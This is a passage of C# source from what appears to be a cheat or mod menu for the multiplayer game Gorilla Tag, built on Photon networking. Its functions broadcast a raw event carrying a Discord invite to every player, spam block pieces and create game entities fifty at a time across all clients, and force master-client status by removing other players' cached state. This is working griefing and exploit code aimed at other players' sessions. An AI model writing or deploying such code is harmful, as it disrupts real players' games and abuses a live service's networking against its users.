                return;
            }

            var client = Photon.Voice.PUN.PhotonVoiceNetwork.Instance.Client;
            object[] eventData = new object[]
            {
                (byte)0,
                (byte)1,
                new object[] { new Dictionary<byte, object> { { 1, 0 }, { 2, 0 }, { 3, 0 }, { 4, PluginInfo.DiscordInvite }, { 5, 0 } } }
            };

            client.OpRaiseEvent((byte)202, eventData, new Photon.Realtime.RaiseEventOptions { Receivers = Photon.Realtime.ReceiverGroup.All }, new ExitGames.Client.Photon.SendOptions { Reliability = false, Channel = 0 });
        }

        // Credits to Malachi_New <@1276116949893517363>
        public static void LogSpamBlocks()
        {
            if (!Networking.IsMasterClient)
            {
                Notifications.SendFormat("red", "ERROR", "You are not master client.");
                return;
            }

            if (!Players.ActiveRigs.Any(rig => rig.zoneEntity.currentZone == GTZone.monkeBlocks))
            {
                Notifications.SendFormat("red", "ERROR", "Someone must be in monke blocks.");
                return;
            }

            iiMenu.Libraries.Entities.Blocks.CreatePiece(-741198570,
                References.LocalRig.transform.position, Quaternion.identity, 0);
        }

        // Credits to Malachi_New <@1276116949893517363>
        public static void LogSpamEntities(int hash)
        {
            GTZone zone = References.LocalRig.zoneEntity.currentZone;
            if (zone != GTZone.ghostReactor && zone != GTZone.ghostReactorDrill && zone != GTZone.ghostReactorTunnel && ManagerRegistry.GorillaGameManager.GameType() != GameModeType.SuperInfect)
            {
                Notifications.SendFormat("red", "ERROR", "You must be in ghost reactor or a super infection gamemode.");
                return;
            }

            GameEntityManager manager = GameEntityManager.GetManagerForZone(zone);
            if (manager == null)
                return;

            for (int i = 0; i < 50; i++)
                iiMenu.Libraries.Entities.GameEntities.CreateItem(RpcTarget.All, hash,
                    References.LocalRig.transform.position + new Vector3(0f, 25f, 0f),
                    Quaternion.identity, Vector3.zero, Vector3.zero, manager: manager);
        }

        #endregion

        public static void SetMasterClientByKick()
        {
            if (Networking.IsMasterClient)
                return;

            int myActor = PhotonNetwork.LocalPlayer.ActorNumber;

            foreach (Player player in PhotonNetwork.PlayerList.Where(p => p.ActorNumber < myActor).OrderByDescending(p => p.ActorNumber))
                PhotonNetwork.OpRemoveCompleteCacheOfPlayer(player.ActorNumber);

            RPCProtection();
        }
    }
}
